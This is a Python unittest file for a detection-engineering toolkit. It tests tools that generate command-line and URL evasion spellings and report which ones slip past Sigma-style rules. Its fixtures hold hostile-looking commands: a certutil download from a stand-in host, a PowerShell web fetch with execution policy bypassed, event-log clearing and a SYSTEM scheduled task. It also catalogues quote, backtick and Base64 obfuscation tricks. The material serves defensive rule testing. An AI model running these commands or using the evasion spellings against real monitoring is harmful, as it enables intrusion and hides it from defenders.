"""Each technique answers its question by itself, all of them run once together, and a rule from outside
the library is told which spellings slip past it."""
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from types import MappingProxyType

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "tools"))
sys.path.insert(0, str(ROOT))

import certify  # noqa: E402
import scan  # noqa: E402
import techniques  # noqa: E402

SAMPLE = ROOT / "samples" / "replay"
WEAK = """title: Encoded PowerShell
logsource: {product: windows, category: process_creation}
detection:
  selection:
    Image|endswith: '\\powershell.exe'
    CommandLine|contains: 'powershell.exe -enc '
  condition: selection
"""
PLAIN = """title: Certutil cache
logsource: {product: windows, category: process_creation}
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: 'urlcache'
  condition: selection
"""
LOGON = """title: Failed logon
logsource: {product: windows, service: security}
detection:
  selection: {EventID: 4625}
  condition: selection
"""
CERTUTIL = {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://x/a.exe a.exe"}



def tool(name: str, *args: str, cwd: Path | None = None) -> subprocess.CompletedProcess:
    return subprocess.run([sys.executable, str(ROOT / "tools" / f"{name}.py"), *args], capture_output=True, text=True,
                          encoding="utf-8", cwd=cwd, env={"PYTHONUTF8": "1", "NO_BANNER": "1", "PATH": ""})


class TheTable(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.doc = techniques.load()

    def test_it_is_sound_and_its_page_is_current(self):
        self.assertEqual(techniques.problems(self.doc), [])
        self.assertEqual(techniques.PAGE.read_text(encoding="utf-8"), techniques.page(self.doc))

    def test_there_are_eight_and_each_leads_to_another_until_the_first_returns(self):
        known = techniques.by_id(self.doc)
        self.assertEqual(len(known), 8)
        at, walked = "certify", []
        for _ in known:
            walked.append(at)
            at = known[at]["then"]
        self.assertEqual(at, "certify")
        self.assertEqual(sorted(walked), sorted(known))

    def test_a_command_that_does_not_exist_is_reported(self):
        doc = json.loads(json.dumps(self.doc))
        doc["techniques"][0]["run"] = "rasd nosuch RULE.yml"
        self.assertIn("`rasd nosuch RULE.yml` is not a rasd command", techniques.problems(doc))

    def test_a_chain_that_skips_a_technique_is_reported(self):
        doc = json.loads(json.dumps(self.doc))
        doc["techniques"][0]["then"] = "certify"
        self.assertTrue(any("does not pass through every technique" in p for p in techniques.problems(doc)))

    def test_every_technique_can_be_tried_on_the_files_the_clone_ships_with(self):
        for t in self.doc["techniques"]:
            command, *args = t["try"].split()[1:]
            out = tool(command, *args, cwd=ROOT)
            self.assertEqual(out.returncode, 0, f"{t['try']}\n{out.stdout[-400:]}{out.stderr[-400:]}")
            self.assertTrue(out.stdout.strip(), t["try"])

    def test_a_try_that_names_a_missing_file_is_reported(self):
        doc = json.loads(json.dumps(self.doc))
        doc["techniques"][0]["try"] = "rasd certify detect/detections/nosuch/rule.yml"
        self.assertTrue(any("is not in the repository" in p for p in techniques.problems(doc)))

    def test_one_technique_is_described_with_what_follows_it(self):
        out = tool("techniques", "silence")
        self.assertEqual(out.returncode, 0, out.stderr)
        for word in ("run      rasd silence EXPORT", "try      rasd silence samples/", "takes", "gives", "alone", "then     rasd infer EXPORT"):
            self.assertIn(word, out.stdout)
        self.assertEqual(tool("techniques", "nosuch").returncode, 2)


class TheStepAfter(unittest.TestCase):
    """The closing line is read from the result, not fixed per technique."""

    def test_silence_points_to_the_routes_only_when_something_is_unattested(self):
        self.assertIn("3 detection-host pair(s) are quiet without proof", techniques.after("silence", {"counts": {"unattested": 3}}, "x.jsonl"))
        self.assertNotIn("without proof", techniques.after("silence", {"counts": {"unattested": 0}}, "x.jsonl"))

    def test_infer_tells_an_export_with_no_alert_from_one_fully_seen(self):
        self.assertIn("no alert in this export", techniques.after("infer", {"counts": {"alerts": 0}}, "x.jsonl"))
        self.assertIn("every implied step was seen", techniques.after("infer", {"counts": {"alerts": 2, "unseen": 0}}, "x.jsonl"))
        self.assertIn("2 implied step(s) raised no alert", techniques.after("infer", {"counts": {"alerts": 2, "unseen": 2}}, "x.jsonl"))

    def test_adopt_names_what_waits(self):
        self.assertIn("1 detection(s) wait on a field", techniques.after("adopt", {"counts": {"fix first": 1, "hold": 4}}, "x.jsonl"))
        self.assertIn("4 detection(s) are held", techniques.after("adopt", {"counts": {"fix first": 0, "hold": 4}}, "x.jsonl"))

    def test_every_export_reading_technique_ends_with_it(self):
        log = str(SAMPLE / "lab-day.jsonl")
        for name, args in (("doctor", [log]), ("adopt", ["--sample"]), ("silence", [log])):
            out = tool(name, *args)
            self.assertEqual(out.returncode, 0, out.stderr)
            self.assertTrue(out.stdout.strip().splitlines()[-1].startswith("next: "), name)


class ARuleFromOutside(unittest.TestCase):
    def certify_file(self, text: str) -> tuple[dict, str]:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "rule.yml"
            path.write_text(text, encoding="utf-8")
            told = certify.outside(str(path))
            out = tool("certify", "rule.yml", cwd=Path(tmp))
        self.assertEqual(out.returncode, 0, out.stderr)
        return told, out.stdout

    def test_a_rule_tied_to_one_spelling_is_shown_each_spelling_that_slips(self):
        told, printed = self.certify_file(WEAK)
        self.assertEqual(told["state"], "evaded")
        slips = {e["variant"] for e in told["evasions"]}
        self.assertLessEqual({"exe_no_extension", "exe_quoted", "cmd_double_space", "ps_slash_prefix"}, slips)
        self.assertIn(f"{len(slips)} slip past", printed)
        self.assertIn("powershell -enc", printed)
        self.assertIn(f"next: {len(slips)} spelling(s) slip past", printed)

    def test_a_rule_that_holds_is_told_how_many_were_tried_and_what_that_does_not_prove(self):
        told, printed = self.certify_file(PLAIN)
        self.assertEqual(told["state"], "held")
        self.assertGreater(told["tried"], 0)
        self.assertIn(f"{told['tried']} tried on that event", printed)
        self.assertIn("none slips past", printed)
        self.assertEqual({e["category"] for e in told["plausible"]}, {"plausible"})

    def test_a_rule_that_is_not_a_process_creation_is_said_not_to_be_tried(self):
        told, printed = self.certify_file(LOGON)
        self.assertEqual(told["state"], "not judged")
        self.assertIn("spellings not tried", printed)

    def test_a_folder_is_read_for_every_file_that_holds_a_detection(self):
        with tempfile.TemporaryDirectory() as tmp:
            deep = Path(tmp) / "a" / "b"
            deep.mkdir(parents=True)
            (deep / "one.yml").write_text(WEAK, encoding="utf-8")
            (Path(tmp) / "two.yaml").write_text(LOGON, encoding="utf-8")
            (Path(tmp) / "config.yml").write_text("name: not a rule\n", encoding="utf-8")
            (Path(tmp) / "broken.yml").write_text("a: [1, 2\n", encoding="utf-8")
            found = certify.rule_files([tmp])
            self.assertEqual([Path(f).name for f in found], ["one.yml", "two.yaml"])
            empty = Path(tmp) / "empty"
            empty.mkdir()
            self.assertNotEqual(tool("certify", str(empty)).returncode, 0)

    def test_the_library_s_own_run_prints_no_outside_answer(self):
        out = tool("certify", "--filter", "T1046")
        self.assertEqual(out.returncode, 0, out.stderr)
        self.assertNotIn("spellings", out.stdout)


class WiderSpellings(unittest.TestCase):
    """Spellings that hold for most command-line programs are offered as plausible and kept out of the gate."""

    def names(self, event: dict, wider: bool) -> dict:
        import fuzz
        return {name: (cat, new) for name, cat, new in fuzz.variants(event, wider)}

    def test_the_gate_s_own_set_is_unchanged_by_them(self):
        self.assertFalse(set(self.names(CERTUTIL, False)) & {"arg_empty_quotes", "arg_quoted_half", "arg_tab_separator"})

    def test_quotes_inside_an_argument_a_slash_for_a_dash_and_a_tab_are_added_as_plausible(self):
        got = self.names(CERTUTIL, True)
        self.assertEqual(got["arg_empty_quotes"][1]["CommandLine"], 'certutil.exe -url""cache -sp""lit -f http://""x/a.exe a.""exe')
        self.assertEqual(got["arg_quoted_whole"][1]["CommandLine"], 'certutil.exe "-urlcache" "-split" "-f" http://x/a.exe a.exe')
        self.assertEqual(got["switch_dash_to_slash"][1]["CommandLine"], "certutil.exe /urlcache /split /f http://x/a.exe a.exe")
        self.assertIn("\t", got["arg_tab_separator"][1]["CommandLine"])
        for name in ("arg_empty_quotes", "arg_quoted_half", "arg_quoted_whole", "switch_dash_to_slash", "arg_tab_separator"):
            self.assertEqual(got[name][0], "plausible", name)

    def test_an_argument_already_quoted_is_left_as_it_is(self):
        event = {**CERTUTIL, "CommandLine": 'certutil.exe -f "C:\\Program Files\\a b.exe"'}
        self.assertIn('"C:\\Program Files\\a b.exe"', self.names(event, True)["arg_quoted_whole"][1]["CommandLine"])

    def test_a_process_that_is_not_windows_gets_none_of_them(self):
        event = {"Image": "/usr/bin/bash", "CommandLine": "bash -c whoami --all"}
        self.assertEqual(set(self.names(event, True)), set(self.names(event, False)))

    def test_powershell_keeps_its_own_spellings(self):
        event = {"Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe -enc AAAA"}
        self.assertFalse(set(self.names(event, True)) - set(self.names(event, False)))

    SCHTASKS = MappingProxyType({"Image": "C:\\Windows\\System32\\schtasks.exe",
                                 "CommandLine": "schtasks /create /s FS01 /ru SYSTEM /tn t1 /tr C:\\Windows\\svc.exe"})

    def test_a_spelling_a_program_was_seen_to_accept_is_in_the_gate_as_proven(self):
        import fuzz
        got = {name: cat for name, cat, _new in fuzz.variants(dict(self.SCHTASKS), proven=True)}
        for form in fuzz.QUOTE_FORMS:
            self.assertEqual(got.get(form), "proven", form)
        self.assertFalse(set(self.names(dict(self.SCHTASKS), False)) & set(fuzz.QUOTE_FORMS), "only the gate and --wider ask for them")
        wider = self.names(dict(self.SCHTASKS), True)
        self.assertEqual({wider[form][0] for form in fuzz.QUOTE_FORMS}, {"proven"}, "never offered a second time as plausible")

    def test_a_spelling_a_program_was_seen_to_refuse_is_not_tried_against_it(self):
        for image, line in (("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe shell32.dll,ShellExec_RunDLL C:\\PerfLogs\\a.exe"),
                            ("C:\\Windows\\System32\\wbem\\WMIC.exe", "wmic nteventlog where filename='security' call cleareventlog")):
            got = self.names({"Image": image, "CommandLine": line}, True)
            self.assertFalse({"arg_empty_quotes", "arg_quoted_half"} & set(got), image)
            self.assertIn("arg_tab_separator", got, "what was not run against it stays plausible")

    def test_a_renamed_program_is_still_the_program_that_was_run(self):
        import fuzz
        event = {**self.SCHTASKS, "Image": "C:\\Users\\Public\\wuauhelper.exe", "OriginalFileName": "schtasks.exe"}
        self.assertEqual(fuzz._program(event), "schtasks.exe")
        self.assertIn("arg_empty_quotes", {n for n, _c, _e in fuzz.variants(event, proven=True)})

    def test_every_entry_of_the_record_names_its_run_and_what_was_seen(self):
        import fuzz
        import yaml
        doc = yaml.safe_load(fuzz.PROGRAMS.read_text(encoding="utf-8"))
        self.assertTrue(doc["programs"])
        self.assertLessEqual({*fuzz.QUOTE_FORMS, *fuzz.TICK_FORMS}, set(doc["forms"]), "every spelling the gate writes is described")
        for program, forms in doc["programs"].items():
            self.assertEqual(program, program.lower())
            for form, row in forms.items():
                self.assertIn(form, doc["forms"], program)
                self.assertIn(row["state"], ("accepted", "refused"), program)
                self.assertIn(row["run"], doc["runs"], program)
                self.assertTrue(row["command"] and row["saw"], f"{program} {form}")

    def test_a_proven_spelling_counts_as_caught_when_a_shadow_reads_it_and_no_other_does(self):
        import fuzz
        report = fuzz.fuzz("T1685.005_event_log_clearing")["T1685.005_event_log_clearing"]
        self.assertFalse(report["bypasses"])
        self.assertEqual({row["shadow"] for row in report["shadowed"]},
                         {"quote_inside_wevtutil_verb", "quote_inside_cmdlet_name", "name_inside_encoded_command"})
        self.assertTrue(all(":arg_" in row["id"] or ":ps_tick_" in row["id"] or ":ps_encoded_" in row["id"] for row in report["shadowed"]),
                        "a shadow answers for quotes and backticks inside a word, for code moved into Base64, and for nothing else")
        self.assertEqual({row["shadow"] for row in report["shadowed"] if ":ps_encoded_" in row["id"]}, {"name_inside_encoded_command"})
        schtasks = fuzz.fuzz("T1053.005_schtasks")["T1053.005_schtasks_suspicious_creation"]
        self.assertFalse(schtasks["bypasses"])
        self.assertEqual({row["shadow"] for row in schtasks["shadowed"]}, {"quote_inside_switch_or_action"})

    def test_a_plausible_spelling_cannot_be_made_a_gate(self):
        self.assertEqual(tool("fuzz", "--wider", "--check").returncode, 2)
        self.assertEqual(tool("fuzz", "--wider", "--update-baseline").returncode, 2)

    def test_an_outside_rule_is_told_which_may_slip_and_to_try_them(self):
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "rule.yml").write_text(PLAIN, encoding="utf-8")
            out = tool("certify", "rule.yml", cwd=Path(tmp))
        self.assertIn("may slip", out.stdout)
        self.assertIn("run each once against the program the rule names", out.stdout)


class Backticks(unittest.TestCase):
    """A backtick is written into PowerShell code only where Windows PowerShell was seen to accept one on a lab host."""

    POWERSHELL = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    LINE = ("powershell.exe -NoProfile -ExecutionPolicy Bypass -c \"Register-ScheduledTask -TaskName t -Xml (Get-Content C:\\Users\\Public\\t.xml -Raw); "
            "[System.IO.File]::Exists('C:\\Windows\\Temp\\a'); iwr https://203.0.113.10/a -OutFile ${env:TEMP}\\a; $env:APPDATA\"")

    def forms(self, image: str = POWERSHELL, line: str = LINE, **tiers) -> dict:
        import fuzz
        return {name: (cat, new["CommandLine"]) for name, cat, new in fuzz.variants({"Image": image, "CommandLine": line}, **tiers)
                if name.startswith("ps_tick_")}

    def test_each_form_is_written_where_it_was_accepted(self):
        import fuzz
        got = self.forms(proven=True)
        self.assertEqual(set(got), set(fuzz.TICK_FORMS))
        self.assertEqual({cat for cat, _line in got.values()}, {"proven"})
        self.assertIn("Register-Sc`heduledTask", got["ps_tick_cmdlet"][1])
        self.assertIn("Get-C`ontent", got["ps_tick_cmdlet"][1])
        self.assertIn("Register-Sch`EduledTask", got["ps_tick_cmdlet_capital"][1], "an escape letter is written as a capital")
        self.assertIn("C:\\U`sers\\Pub`lic\\t.`xml", got["ps_tick_path"][1])
        self.assertIn("C:\\Us`Ers\\Pu`Blic\\t.xml", got["ps_tick_path_capital"][1])
        self.assertIn("https`://203.0.113.10", got["ps_tick_url"][1])
        self.assertIn("${env:TE`MP}", got["ps_tick_braced_variable"][1])

    def test_no_backtick_is_written_where_it_was_refused(self):
        for name, (_cat, line) in self.forms(proven=True).items():
            self.assertIn("powershell.exe -NoProfile -ExecutionPolicy Bypass -c ", line, f"{name}: the host's own switches")
            self.assertIn("-TaskName t -Xml (", line, f"{name}: parameter names")
            self.assertIn("-Raw);", line, f"{name}: parameter names")
            self.assertIn("[System.IO.File]::Exists(", line, f"{name}: a type and a member")
            self.assertIn("'C:\\Windows\\Temp\\a'", line, f"{name}: single-quoted text")
            self.assertIn("$env:APPDATA", line, f"{name}: a variable with no braces")

    def test_a_backtick_never_stands_before_a_lower_case_escape_letter(self):
        import re

        import fuzz
        from common import load_detections
        seen = 0
        for d in load_detections():
            for event in d.tests("true_positive"):
                for name, _cat, new in fuzz.variants(event, wider=True):
                    if name.startswith("ps_tick_"):
                        seen += 1
                        self.assertIsNone(re.search("`[0abefnrtuv]", new["CommandLine"]), f"{d.id} {name}: {new['CommandLine']}")
        self.assertGreater(seen, 30)

    def test_the_gate_writes_them_for_windows_powershell_and_the_wider_tier_for_pwsh(self):
        pwsh = "C:\\Program Files\\PowerShell\\7\\pwsh.exe"
        self.assertFalse(self.forms(image=pwsh, proven=True), "never run against pwsh, so not in the gate")
        self.assertEqual({cat for cat, _line in self.forms(image=pwsh, wider=True).values()}, {"plausible"})
        self.assertFalse(self.forms(), "the rule's own set is unchanged")
        renamed = self.forms(image="C:\\Users\\Public\\host.exe", proven=True)
        self.assertFalse(renamed, "a file that is not PowerShell by name or by its version resource gets none")

    def test_a_process_that_is_not_powershell_gets_none(self):
        self.assertFalse(self.forms(image="C:\\Windows\\System32\\cmd.exe", line="cmd.exe /c Register-ScheduledTask C:\\Users\\Public\\a", wider=True))

    def test_a_shadow_answers_for_them_in_both_tiers(self):
        import fuzz
        for wider in (False, True):
            report = fuzz.fuzz("T1053.005_powershell", wider=wider)["T1053.005_powershell_scheduled_task_creation"]
            self.assertFalse(report["bypasses"], f"wider={wider}")
            ticked = [row for row in report["shadowed"] if ":ps_tick_" in row["id"]]
            self.assertEqual({row["shadow"] for row in ticked}, {"quote_inside_cmdlet_name"})
            self.assertGreater(len(ticked), 25)

    def test_the_summary_names_what_each_kind_of_spelling_was_tried_against(self):
        import fuzz
        quoted, ticked, _moved, _paths = fuzz.proven_lines()
        self.assertIn("tried against schtasks.exe, wevtutil.exe; not tried against rundll32.exe, wmic.exe, which refused it", quoted)
        self.assertIn("a backtick inside a command name", ticked)
        self.assertTrue(ticked.endswith("tried against powershell.exe"))


class EncodedCommands(unittest.TestCase):
    """The code after -Command is moved into an encoded command the ways Windows PowerShell was seen to run one."""

    POWERSHELL = Backticks.POWERSHELL
    LINE = 'powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "Clear-EventLog -LogName Security; exit 0"'

    def forms(self, image: str = POWERSHELL, line: str = LINE, **tiers) -> dict:
        import fuzz
        return {name: (cat, new["CommandLine"]) for name, cat, new in fuzz.variants({"Image": image, "CommandLine": line}, **tiers)
                if name.startswith("ps_encoded_")}

    def test_each_form_decodes_to_the_code_the_command_line_gave(self):
        import certify
        import encoded
        import fuzz
        got = self.forms(proven=True)
        self.assertEqual(set(got), set(fuzz.ENCODED_FORMS))
        self.assertEqual({cat for cat, _line in got.values()}, {"proven"})
        for name, (_cat, line) in got.items():
            argv = certify.crt_argv(line)
            self.assertEqual(argv[:4], ["powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass"], name)
            self.assertEqual(argv[4], "-EncodedCommand", name)
            self.assertEqual(encoded.text(argv[5]), "Clear-EventLog -LogName Security; exit 0", name)
            self.assertNotIn("Clear-EventLog", line, name)
        self.assertEqual(got["ps_encoded_quote_inside"][1].count('"'), 2)
        self.assertIn(" ", certify.crt_argv(got["ps_encoded_blank_inside"][1])[5])

    def test_every_spelling_the_gate_writes_was_accepted_on_the_lab(self):
        import fuzz
        seen = fuzz.programs()["powershell.exe"]
        for name in fuzz.ENCODED_FORMS:
            self.assertEqual(seen.get(name), "accepted", name)

    def test_the_gate_writes_them_for_windows_powershell_and_the_wider_tier_for_pwsh(self):
        pwsh = "C:\\Program Files\\PowerShell\\7\\pwsh.exe"
        self.assertFalse(self.forms(image=pwsh, proven=True), "never run against pwsh, so not in the gate")
        self.assertEqual({cat for cat, _line in self.forms(image=pwsh, wider=True).values()}, {"plausible"})
        self.assertFalse(self.forms(), "the rule's own set is unchanged")
        self.assertFalse(self.forms(line="powershell.exe -NoProfile -File C:\\x.ps1", proven=True), "no code on the command line")
        self.assertFalse(self.forms(line="powershell.exe -NoProfile -enc ZQB4AGkAdAA=", proven=True), "already encoded")

    def test_code_given_without_the_switch_is_moved_too(self):
        import certify
        import encoded
        got = self.forms(line="powershell.exe -NoProfile -ExecutionPolicy Bypass -w hidden Clear-EventLog -LogName Security", proven=True)
        argv = certify.crt_argv(got["ps_encoded_command"][1])
        self.assertEqual(argv[:6], ["powershell.exe", "-NoProfile", "-ExecutionPolicy", "Bypass", "-w", "hidden"])
        self.assertEqual(argv[6], "-EncodedCommand")
        self.assertEqual(encoded.text(argv[7]), "Clear-EventLog -LogName Security")
        self.assertFalse(self.forms(image="C:\\Windows\\System32\\cmd.exe", line='cmd.exe /c "echo -Command x"', wider=True))

    def test_another_letter_case_leaves_an_encoded_value_as_it_is(self):
        import encoded
        import fuzz

        def cased(line, image=None):
            got = {name: new["CommandLine"] for name, _cat, new in fuzz.t_case({"Image": image or self.POWERSHELL, "CommandLine": line})}
            self.assertEqual(set(got), {"case_upper", "case_alternating"})
            return got

        value = "QwBsAGUAYQByAC0ARQB2AGUAbgB0AEwAbwBnACAAeAA="
        for line in (f"powershell.exe -NoProfile -EncodedCommand {value}", f'powershell.exe -nop -e "{value[:9]} {value[9:]}" -NoLogo',
                     f'powershell.exe "-enc" {value}', f'powershell.exe /"EC" {value} -NonInteractive',
                     f'powershell.exe -w hidden -ep bypass --enc {value[:9]}"{value[9:14]}"{value[14:]}'):
            for name, new in cased(line).items():
                self.assertNotEqual(new, line, name)
                self.assertEqual(new.lower(), line.lower(), name)
                (start, end), = fuzz._encoded_values(new)
                self.assertEqual(encoded.text(new[start:end].replace('"', "")), "Clear-EventLog x", name)
        self.assertEqual(cased(f"powershell.exe -NoProfile -EncodedCommand {value}")["case_upper"],
                         f"POWERSHELL.EXE -NOPROFILE -ENCODEDCOMMAND {value}")
        self.assertEqual(cased(f"powershell.exe -ec {value} -encodeda {value} -nologo")["case_upper"],
                         f"POWERSHELL.EXE -EC {value} -ENCODEDA {value} -NOLOGO", "each value is kept")
        # what the host does not read as an encoded command changes case like the rest of the line
        for line in ("powershell.exe -c Get-Item x -ea stop -e abc", "powershell.exe Out-File -Encoding ascii -e abc",
                     "powershell.exe -File a.ps1 -e abc", "powershell.exe -ExecutionPolicy bypass -ex abc -ep abc"):
            self.assertEqual(cased(line)["case_upper"], line.upper(), line)
        self.assertEqual(cased("cmd.exe /c tool -e abc", "C:\\Windows\\System32\\cmd.exe")["case_upper"], "CMD.EXE /C TOOL -E ABC",
                         "only a PowerShell value is kept")

    def test_a_shadow_answers_for_them_in_both_tiers(self):
        import fuzz
        for wider in (False, True):
            for detection in ("T1053.005_powershell_scheduled_task_creation", "T1685.005_event_log_clearing"):
                report = fuzz.fuzz(detection, wider=wider)[detection]
                self.assertFalse(report["bypasses"], f"{detection} wider={wider}")
                moved = [row for row in report["shadowed"] if ":ps_encoded_" in row["id"]]
                self.assertEqual({row["shadow"] for row in moved}, {"name_inside_encoded_command"})
                self.assertGreaterEqual(len(moved), 12)

    def test_the_summary_names_what_the_encoded_spellings_were_tried_against(self):
        import fuzz
        self.assertTrue(fuzz.proven_lines()[2].startswith("the code a command line gives PowerShell, moved into an encoded command"))
        self.assertTrue(fuzz.proven_lines()[2].endswith("tried against powershell.exe"))


class UrlPaths(unittest.TestCase):
    """A logged URL path written another way: the forms the gate tries, what a shadow answers for, and the record of
    what the lab's own web servers did with each."""

    def test_a_record_with_a_logged_path_is_written_again_and_no_other_record_is(self):
        import fuzz
        import urlpath
        event = {"cs-uri-stem": "/api/v1/backup", "cs-method": "GET", "c-ip": "10.0.0.33"}
        made = {name: new["cs-uri-stem"] for name, cat, new in fuzz.variants(event) if name.startswith("url_")}
        self.assertEqual(made, {"url_empty_segment": "//api/v1/backup", "url_empty_inside": "/api/v1//backup",
                                "url_self_reference": "/api/v1/./backup", "url_detour": "/x7/../api/v1/backup",
                                "url_escape": "/%61pi/v1/backup", "url_escape_number": "/api/v%31/backup"})
        self.assertEqual(set(made), set(fuzz.URL_FORMS))
        self.assertTrue(all(urlpath.routed(raw) == "/api/v1/backup" for raw in made.values()))
        self.assertEqual({cat for name, cat, _new in fuzz.variants(event) if name.startswith("url_")}, {"proven"})
        process = {"Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c dir"}
        self.assertFalse([name for name, _c, _e in fuzz.variants(process, wider=True) if name.startswith("url_")])

    def test_the_gate_holds_both_web_rules_to_the_forms_and_their_shadows_answer(self):
        import fuzz
        for rule, shadow in (("T1595.003_decoy_web_path_request", "path_spelled_another_way"),
                             ("T1039_decoy_document_beacon", "token_path_spelled_another_way")):
            report = fuzz.fuzz(rule)[rule]
            self.assertGreater(report["tried"], 0, rule)
            self.assertFalse(report["bypasses"], rule)
            self.assertEqual({row["shadow"] for row in report["shadowed"]}, {shadow})
            self.assertTrue(all(":url_" in row["id"] for row in report["shadowed"]), rule)

    def test_the_record_says_what_each_lab_web_server_answered(self):
        import fuzz
        import urlpath
        import yaml
        doc = yaml.safe_load(fuzz.PROGRAMS.read_text(encoding="utf-8"))
        self.assertLessEqual(set(fuzz.URL_FORMS), set(doc["forms"]), "every spelling the gate writes is described")
        servers = fuzz.web_servers()
        self.assertEqual(len(servers), 3)
        for server, forms in doc["web_servers"].items():
            self.assertTrue(set(forms) & set(fuzz.URL_FORMS), server)
            for form, row in forms.items():
                self.assertIn(form, doc["forms"], server)
                self.assertIn(row["state"], ("accepted", "refused"), server)
                self.assertIn(row["run"], doc["runs"], server)
                self.assertTrue(row["request"] and row["saw"], f"{server} {form}")
                self.assertIsNotNone(urlpath.routed(row["request"]), row["request"])
        for form in fuzz.URL_FORMS:
            self.assertTrue(any(seen.get(form) == "accepted" for seen in servers.values()),
                            f"{form}: a form is in the gate because a server of the lab was seen to route it")
        self.assertNotIn("url_deep_detour", fuzz.URL_FORMS, "no rule or shadow reads it, so the gate does not ask for it")
        line = next(text for text in fuzz.proven_lines() if text.startswith("a URL path written another way"))
        self.assertIn("every form sent was routed like the path itself by beacon_web.py with a decoy route, in part by "
                      "Juice Shop 17.1.1 on Express, beacon server of 6 December", line)

    def test_the_lab_application_routes_the_two_forms_the_old_object_rule_did_not_read(self):
        """What Juice Shop answered on the lab host: one more slash and the number as its escape reach the same
        object, and the rule of the object-ID correlation reads both. The rule as it stood read neither."""
        import re
        import fuzz
        import yaml
        seen = fuzz.web_servers()["Juice Shop 17.1.1 on Express"]
        self.assertEqual({form for form, state in seen.items() if state == "accepted"},
                         {"url_empty_segment", "url_empty_inside", "url_escape_number"})
        base = yaml.safe_load((ROOT / "detect" / "correlations" / "T1190_object_id_enumeration" / "base.yml").read_text(encoding="utf-8"))
        now = re.compile(base["detection"]["selection_object"]["cs-uri-stem|re"])
        before = re.compile(r"(?i)/(basket|user|account|profile|wallet)s?/\d+/?$")
        for raw in ("/rest/basket//2", "/rest/basket/%32", "//rest/basket//%32"):
            self.assertTrue(now.search(raw), raw)
            self.assertIsNone(before.search(raw), raw)

    def test_what_the_record_says_is_what_the_kept_boards_hold(self):
        import json
        import urlpath
        import yaml
        import fuzz
        doc = yaml.safe_load(fuzz.PROGRAMS.read_text(encoding="utf-8"))
        boards = {"beacon_web.py with a decoy route": "azure-20261210-decoy-web-path", "beacon server of 6 December": "azure-20261210-token-path"}
        for server, board in boards.items():
            folder = ROOT / "purple" / "evasion_board" / board
            answers = {json.loads(line)["cs-uri-stem"].lower(): json.loads(line)["sc-status"]
                       for line in (folder / "export.jsonl").read_text(encoding="utf-8").splitlines()}
            plain = next(s for s in json.loads((folder / "board.json").read_text(encoding="utf-8")) if s["kind"] == "core")
            own = str(plain["answer"])
            for form, row in doc["web_servers"][server].items():
                got = answers[row["request"].lower()]
                self.assertEqual(got == own, row["state"] == "accepted", f"{server} {form}: answered {got}, the path itself {own}")
                self.assertIsNotNone(urlpath.routed(row["request"]), row["request"])


STRICT = """title: Task From The Temp Folder
logsource: {product: windows, category: process_creation}
detection:
  selection:
    Image|endswith: '\\schtasks.exe'
    CommandLine|contains: '%TEMP%\\upd'
  condition: selection
"""


class WhatASensorWrites(unittest.TestCase):
    """Sysmon holds each percent sign of a command line twice: the form the gate writes, what reads it back, what a
    rule from outside is told, and the record of what each sensor of the lab host wrote."""

    TYPED = 'schtasks /create /tn Upd /tr "%TEMP%\\upd.exe" /sc onlogon'
    SYSMON = MappingProxyType({"Channel": "Microsoft-Windows-Sysmon/Operational", "EventID": 1})

    def test_the_record_as_sysmon_writes_it(self):
        import sensor
        typed = {"Image": "C:\\Windows\\System32\\schtasks.exe", "CommandLine": self.TYPED}
        self.assertEqual(sensor.written(typed)["CommandLine"], 'schtasks /create /tn Upd /tr "%%TEMP%%\\upd.exe" /sc onlogon')
        self.assertEqual(sensor.written({**typed, **self.SYSMON})["CommandLine"], sensor.written(typed)["CommandLine"])
        self.assertIsNone(sensor.written({**typed, "CommandLine": "schtasks /query"}), "nothing Sysmon would write another way")
        self.assertIsNone(sensor.written({**typed, "Channel": "Security", "EventID": 4688}), "Security 4688 keeps the sign once")
        self.assertIsNone(sensor.written({"cs-uri-stem": "/a%20b"}))
        linux = {"Image": "/usr/bin/date", "CommandLine": "date +%s"}
        self.assertIsNone(sensor.written(linux), "seen on Windows; nothing is claimed for Sysmon for Linux")
        self.assertIsNone(sensor.written({**linux, "Channel": "Linux-Sysmon/Operational", "EventID": 1}))
        self.assertIsNone(sensor.written({"CommandLine": self.TYPED}), "an event that names no program is not taken for a Windows process")

    def test_a_sysmon_record_is_read_back_and_no_other_record_is(self):
        import sensor
        held = {**self.SYSMON, "CommandLine": 'cmd /c "echo 50%%done & for %%%%i in (1) do rem"'}
        self.assertEqual(sensor.received(held), 'cmd /c "echo 50%done & for %%i in (1) do rem"')
        self.assertEqual(sensor.received({**held, "Channel": "Security", "EventID": 4688}), held["CommandLine"])
        self.assertEqual(sensor.received({**held, "EventID": 13}), held["CommandLine"])
        odd = {**self.SYSMON, "CommandLine": "echo 50%%done 5%"}
        self.assertEqual(sensor.received(odd), odd["CommandLine"], "a run of odd length was not written by doubling")
        for text in ("a%b", "%%", "100%% %TEMP%\\x %1", "", "no sign"):
            self.assertEqual(sensor.received({**self.SYSMON, "CommandLine": text.replace("%", "%%")}), text, text)

    def test_the_gate_writes_each_true_positive_as_the_sensor_would(self):
        import fuzz
        import sensor
        event = {"Image": "C:\\Windows\\System32\\schtasks.exe", "CommandLine": self.TYPED}
        made = [(name, cat, new["CommandLine"]) for name, cat, new in fuzz.variants(event) if name == sensor.FORM]
        self.assertEqual(made, [(sensor.FORM, "sensor", self.TYPED.replace("%", "%%"))])
        self.assertFalse([n for n, _c, _e in fuzz.variants({**event, "CommandLine": "schtasks /query"}, wider=True) if n == sensor.FORM])
        rule = "T1053.005_schtasks_suspicious_creation"
        tried = [new for d in fuzz.load_detections(rule) for ev in d.tests("true_positive") for name, _c, new in fuzz.variants(ev) if name == sensor.FORM]
        self.assertEqual(len(tried), 3, "the library's true positives with a percent sign on the command line")
        self.assertFalse(fuzz.fuzz(rule)[rule]["bypasses"], "the rule looks for the variable anywhere, so it reads both sensors")

